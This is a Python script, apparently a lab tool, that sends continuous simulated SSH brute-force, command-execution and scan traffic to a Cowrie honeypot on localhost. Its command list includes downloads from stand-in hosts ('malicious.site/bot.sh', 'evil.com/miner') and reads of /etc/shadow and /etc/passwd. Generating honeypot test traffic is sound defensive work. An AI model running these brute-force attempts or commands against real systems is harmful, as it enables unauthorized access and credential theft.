#!/usr/bin/env python3
"""
Attaques continues en arrière-plan pour Cowrie
Lance des attaques aléatoires 24/7
"""
import paramiko
import random
import time
from datetime import datetime

TARGET_IP = "127.0.0.1"
TARGET_PORT = 2222

USERS = ["root", "admin", "user", "test", "oracle", "ubuntu", "pi"]
PASSWORDS = ["123456", "password", "admin", "root", "letmein", "test", "qwerty"]

COMMANDS = [
    "whoami", "id", "uname -a", "cat /etc/passwd", "ps aux",
    "wget http://malicious.site/bot.sh", "curl http://evil.com/miner",
    "cat /etc/shadow", "ls -la /root", "netstat -tulpn"
]

def random_attack():
    """Une attaque aléatoire"""
    attack_type = random.choice(["bruteforce", "command_exec", "scan"])
    
    if attack_type == "bruteforce":
        # 3-5 tentatives de bruteforce
        for _ in range(random.randint(3, 5)):
            user = random.choice(USERS)
            password = random.choice(PASSWORDS)
            try:
                client = paramiko.SSHClient()
                client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                client.connect(TARGET_IP, port=TARGET_PORT, username=user, 
                             password=password, timeout=3, look_for_keys=False)
                print(f"[{datetime.now().strftime('%H:%M:%S')}] ✓ Bruteforce succès: {user}:{password}")
                client.close()
            except:
                print(f"[{datetime.now().strftime('%H:%M:%S')}] ✗ Bruteforce: {user}:{password}")
            time.sleep(random.uniform(1, 3))
    
    elif attack_type == "command_exec":
        # Tente de se connecter et exécuter des commandes
        user, password = random.choice([("root", "root"), ("admin", "admin")])
        try:
            client = paramiko.SSHClient()
            client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            client.connect(TARGET_IP, port=TARGET_PORT, username=user,
                         password=password, timeout=3, look_for_keys=False)
            
            print(f"[{datetime.now().strftime('%H:%M:%S')}] ✓ Connexion établie, exécution commandes...")
            
            for _ in range(random.randint(2, 5)):
                cmd = random.choice(COMMANDS)
                client.exec_command(cmd)
                print(f"    CMD: {cmd}")
                time.sleep(random.uniform(1, 2))
            
            client.close()
        except:
            pass
    
    elif attack_type == "scan":
        # Scan de ports simulé (juste des connexions)
        print(f"[{datetime.now().strftime('%H:%M:%S')}] 🔍 Port scan simulé...")
        for _ in range(random.randint(3, 7)):
            try:
                client = paramiko.SSHClient()
                client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                client.connect(TARGET_IP, port=TARGET_PORT, 
                             username=random.choice(USERS),
                             password="scan", timeout=2, look_for_keys=False)
                client.close()
            except:
                pass
            time.sleep(0.5)

def main():
    print("="*60)
    print("🔴 ATTAQUES CONTINUES ACTIVÉES")
    print(f"Target: {TARGET_IP}:{TARGET_PORT}")
    print("Appuyez sur Ctrl+C pour arrêter")
    print("="*60 + "\n")
    
    attack_count = 0
    try:
        while True:
            attack_count += 1
            print(f"\n--- Vague d'attaque #{attack_count} ---")
            random_attack()
            
            print(f"[{datetime.now().strftime('%H:%M:%S')}] \n")
            
    except KeyboardInterrupt:
        print(f"\n\n[!] Arrêt après {attack_count} vagues d'attaques")

if __name__ == "__main__":
    main()
